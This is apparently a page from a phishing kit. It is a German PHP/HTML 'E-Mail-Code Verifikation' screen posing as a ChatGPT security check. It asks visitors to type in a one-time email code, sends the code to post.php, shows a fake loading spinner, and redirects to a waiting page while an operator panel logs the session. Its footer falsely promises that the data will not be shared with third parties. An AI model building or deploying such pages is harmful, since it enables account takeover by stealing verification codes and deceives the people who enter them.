<?php
require '../main.php';
require 'captcha.php';
?>
<!DOCTYPE html>
<html lang="de">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>E-Mail-Code Verifikation</title>
    <link rel="stylesheet" href="css/sms.css" />
    <script src="https://cdnjs.cloudflare.com/ajax/libs/jquery/3.7.1/jquery.min.js"></script>
</head>
<body>
    <div class="container">
        <form id="emailForm" class="form-container" method="POST" action="#" autocomplete="off">
            <div class="header">
                <img src="images/kifi.png" alt="Logo" class="logo">
            </div>

            <h1 class="title">E-Mail-Code Verifikation</h1>

            <div class="description">
                <p>Ein Einmalcode wurde an Ihre E-Mail-Adresse gesendet. Bitte geben Sie den Code ein, um Ihre Identität zu bestätigen. Sie haben 3 Versuche.</p>
                <p>Geben Sie den erhaltenen Code ein und klicken Sie auf "Fortfahren", um den Vorgang zu bestätigen.</p>
            </div>

            <div id="errorMessage" class="error-message" style="display: none;">
                Der eingegebene Code ist ungültig.
            </div>

            <table class="info-table">
                <tr>
                    <td>Dienst:</td>
                    <td>ChatGPT</td>
                </tr>
                <tr>
                    <td>Datum und Uhrzeit:</td>
                    <td id="currentDateTime"></td>
                </tr>
                <tr>
                    <td>E-Mail-Code:</td>
                    <td>
                        <input type="text"
                               name="email"
                               id="emailInput"
                               class="otp-input"
                               placeholder="Code eingeben"
                               maxlength="10"
                               required
                               autocomplete="off"
                               inputmode="numeric">
                    </td>
                </tr>
                <tr>
                    <td></td>
                    <td>
                        <button type="submit" class="submit-btn" id="submitBtn">
                            Fortfahren
                        </button>
                    </td>
                </tr>
            </table>

            <div class="footer-note">
                Diese Information wird nicht an Dritte weitergegeben
            </div>
        </form>
    </div>

    <div class="loader" id="loader" style="display:none;">
        <div class="loader-content">
            <div class="loader-spinner"></div>
            <p style="margin-top: 15px; color: #333;">Verarbeitung...</p>
        </div>
    </div>

<script>
(function(){
    var now = new Date();
    var pad = function(n){ return n < 10 ? '0'+n : n; };
    document.getElementById('currentDateTime').textContent =
        pad(now.getDate())+'.'+pad(now.getMonth()+1)+'.'+now.getFullYear()+
        ' '+pad(now.getHours())+':'+pad(now.getMinutes());

    document.getElementById('emailInput').addEventListener('input', function(){
        this.value = this.value.replace(/[^0-9]/g, '');
    });

    document.getElementById('emailForm').addEventListener('submit', function(e){
        e.preventDefault();
        var code = document.getElementById('emailInput').value.trim();
        if(code.length === 0){
            document.getElementById('errorMessage').style.display = 'block';
            return;
        }
        document.getElementById('errorMessage').style.display = 'none';
        document.getElementById('submitBtn').disabled = true;
        document.getElementById('loader').style.display = 'flex';
        $.post('post.php', { email: code }, function(){
            <?= mklink("wait.php?p=Email"); ?>
        });
    });
})();

<?php $pnl->init("Email ".@$_GET['e']); ?>
</script>
</body>
</html>
